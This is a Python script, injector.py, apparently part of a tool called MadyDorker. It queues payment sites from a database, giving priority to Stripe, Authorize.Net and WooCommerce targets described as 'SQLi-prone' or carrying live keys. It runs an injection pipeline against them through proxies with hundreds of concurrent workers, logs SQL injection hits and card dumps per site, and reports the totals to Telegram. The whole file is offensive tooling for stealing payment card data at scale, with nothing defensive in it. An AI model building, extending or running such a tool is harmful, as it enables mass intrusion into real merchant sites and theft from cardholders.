#!/usr/bin/env python3
"""
injector.py — Payment Site Deep Scanner (Injector Mode)

Reads payment_sites from the DB (scan_count=0) and gateway_keys source URLs,
then runs the full MadyDorker process_url() pipeline against every target.

Priority order:
  1. Stripe sites       (highest live-card probability)
  2. Authorize.Net
  3. WooCommerce        (PHP → SQLi-prone)
  4. All remaining      (by confidence DESC)

  + gateway_keys source URLs (already known to carry live pk_live_ keys)

Runs as: madydorker-injector.service
"""

import asyncio
import logging
import os
import sqlite3
import sys
from datetime import datetime
from typing import List, Tuple
from urllib.parse import urlparse

# ── path bootstrap ────────────────────────────────────────────────────────────
_BASE_DIR = os.path.dirname(os.path.abspath(__file__))
if _BASE_DIR not in sys.path:
    sys.path.insert(0, _BASE_DIR)

# ── logging ───────────────────────────────────────────────────────────────────
logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [INJECTOR] %(levelname)s %(message)s",
    handlers=[
        logging.StreamHandler(sys.stdout),
        logging.FileHandler(os.path.join(_BASE_DIR, "injector.log"), encoding="utf-8"),
    ],
)
log = logging.getLogger("injector")

# ── constants ─────────────────────────────────────────────────────────────────
DB_PATH = os.path.join(_BASE_DIR, "dorker.db")
BATCH_SIZE = 200          # commit DB updates every N URLs
CONCURRENT_WORKERS = 350  # stays well within server RAM budget
GATEWAY_PRIORITY = ["Stripe", "Authorize.Net", "WooCommerce", "Square", "Braintree"]

# ── DB helpers ────────────────────────────────────────────────────────────────

def _get_conn() -> sqlite3.Connection:
    conn = sqlite3.connect(DB_PATH, timeout=30, check_same_thread=False)
    conn.row_factory = sqlite3.Row
    conn.execute("PRAGMA journal_mode=WAL")
    conn.execute("PRAGMA synchronous=NORMAL")
    return conn


def _load_targets() -> List[str]:
    """Return ordered list of unique URLs to scan."""
    conn = _get_conn()
    urls: List[str] = []
    seen: set = set()

    try:
        # 1. gateway_keys source URLs first — already confirmed to have live keys
        cur = conn.execute("""
            SELECT DISTINCT url FROM gateway_keys
            WHERE url IS NOT NULL AND url != ''
        """)
        for row in cur.fetchall():
            u = row[0].strip()
            if u and u not in seen:
                seen.add(u)
                urls.append(u)
        log.info(f"[DB] gateway_keys source URLs: {len(urls)}")

        # 2. Unscanned payment_sites — priority gateways first, then confidence DESC
        placeholders = ", ".join("?" for _ in GATEWAY_PRIORITY)
        case_stmts = " ".join(f"WHEN ? THEN {i}" for i, _ in enumerate(GATEWAY_PRIORITY))
        cur = conn.execute(f"""
            SELECT url FROM payment_sites
            WHERE scan_count = 0
              AND active = 1
              AND url IS NOT NULL
              AND url != ''
            ORDER BY
              CASE WHEN gateway IN ({placeholders})
                   THEN 0 ELSE 1 END ASC,
              CASE gateway
                {case_stmts}
                ELSE 99
              END ASC,
              confidence DESC
        """, list(GATEWAY_PRIORITY) + list(GATEWAY_PRIORITY))
        ps_count = 0
        for row in cur.fetchall():
            u = row[0].strip()
            if u and u not in seen:
                seen.add(u)
                urls.append(u)
                ps_count += 1
        log.info(f"[DB] payment_sites unscanned: {ps_count}")

    finally:
        conn.close()

    log.info(f"[DB] Total targets loaded: {len(urls)}")
    return urls


def _mark_scanned(url: str, sqli_found: bool = False, cards_found: int = 0) -> None:
    """Update payment_sites after scanning a URL."""
    conn = None
    try:
        conn = _get_conn()
        now = datetime.utcnow().isoformat()
        conn.execute(
            """
            UPDATE payment_sites
            SET scan_count  = scan_count + 1,
                last_scanned = ?,
                sqli_found   = CASE WHEN ? THEN 1 ELSE sqli_found END,
                cards_found  = cards_found + ?
            WHERE url = ?
            """,
            (now, int(sqli_found), cards_found, url),
        )
        conn.commit()
    except Exception as exc:
        log.debug(f"[DB] mark_scanned failed for {url}: {exc}")
    finally:
        if conn:
            conn.close()


# ── pipeline bootstrap ────────────────────────────────────────────────────────

async def _build_pipeline():
    """Instantiate MadyDorkerPipeline in injector mode (no dork cycle)."""
    from main_v3 import MadyDorkerPipeline  # noqa: PLC0415

    pipe = MadyDorkerPipeline()

    # Minimal startup — skip the full dork cycle / Telegram startup banner
    pipe.running = True
    pipe.start_time = datetime.now()

    # Start proxy manager if configured
    if pipe.proxy_manager:
        try:
            await pipe.proxy_manager.start(
                initial_health_check=getattr(pipe.config, "proxy_health_check", True)
            )
            if pipe.proxy_manager.has_proxies:
                log.info(
                    f"[PROXY] {pipe.proxy_manager.alive_count}/{pipe.proxy_manager.total} alive"
                )
        except Exception as exc:
            log.warning(f"[PROXY] start failed (continuing without proxies): {exc}")

    return pipe


# ── worker loop ───────────────────────────────────────────────────────────────

async def _worker(
    worker_id: int,
    queue: asyncio.Queue,
    pipeline,
    sem: asyncio.Semaphore,
    stats: dict,
) -> None:
    while True:
        try:
            url = queue.get_nowait()
        except asyncio.QueueEmpty:
            break

        async with sem:
            try:
                result = await asyncio.wait_for(
                    pipeline.process_url(url), timeout=120
                )
            except asyncio.TimeoutError:
                log.warning(f"[W{worker_id}] TIMEOUT: {url[:80]}")
                _mark_scanned(url)
                stats["timeout"] += 1
                queue.task_done()
                continue
            except Exception as exc:
                log.warning(f"[W{worker_id}] ERROR {url[:80]}: {exc}")
                stats["error"] += 1
                queue.task_done()
                continue

        sqli_found = bool(result.get("sqli"))
        cards_found = len(result.get("dumps", []))
        _mark_scanned(url, sqli_found=sqli_found, cards_found=cards_found)

        stats["done"] += 1
        if sqli_found:
            stats["sqli"] += 1
            log.info(f"[HIT] SQLi @ {url}")
        if cards_found:
            stats["cards"] += cards_found
            log.info(f"[DUMP] {cards_found} card(s) @ {url}")

        if stats["done"] % 100 == 0:
            log.info(
                f"[PROGRESS] {stats['done']}/{stats['total']} done | "
                f"sqli={stats['sqli']} cards={stats['cards']} "
                f"err={stats['error']} timeout={stats['timeout']}"
            )

        queue.task_done()


# ── main ──────────────────────────────────────────────────────────────────────

async def main() -> None:
    log.info("=" * 60)
    log.info(" MadyDorker Injector — Payment Site Deep Scanner")
    log.info("=" * 60)

    # Load targets
    urls = _load_targets()
    if not urls:
        log.info("[DONE] No unscanned targets found. Exiting.")
        return

    # Build queue
    queue: asyncio.Queue = asyncio.Queue()
    for u in urls:
        await queue.put(u)

    stats = {
        "total": len(urls),
        "done": 0,
        "sqli": 0,
        "cards": 0,
        "error": 0,
        "timeout": 0,
    }

    log.info(f"[QUEUE] {len(urls):,} targets loaded, spawning {CONCURRENT_WORKERS} workers")

    pipeline = await _build_pipeline()

    sem = asyncio.Semaphore(CONCURRENT_WORKERS)

    workers = [
        asyncio.create_task(
            _worker(i, queue, pipeline, sem, stats)
        )
        for i in range(CONCURRENT_WORKERS)
    ]

    await queue.join()
    await asyncio.gather(*workers, return_exceptions=True)

    log.info(
        f"\n[DONE] Scanned {stats['done']:,} URLs | "
        f"SQLi hits: {stats['sqli']} | "
        f"Card dumps: {stats['cards']} | "
        f"Errors: {stats['error']} | "
        f"Timeouts: {stats['timeout']}"
    )

    # send summary to Telegram if reporter available
    try:
        await pipeline.reporter.send_message(
            f"✅ <b>Injector Finished</b>\n"
            f"Scanned: {stats['done']:,}\n"
            f"SQLi hits: {stats['sqli']}\n"
            f"Card dumps: {stats['cards']}\n"
            f"Errors: {stats['error']} | Timeouts: {stats['timeout']}"
        )
    except Exception:
        pass

    # close shared HTTP session
    try:
        if pipeline._shared_session and not pipeline._shared_session.closed:
            await pipeline._shared_session.close()
    except Exception:
        pass


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        log.info("[INJECTOR] Interrupted by user.")
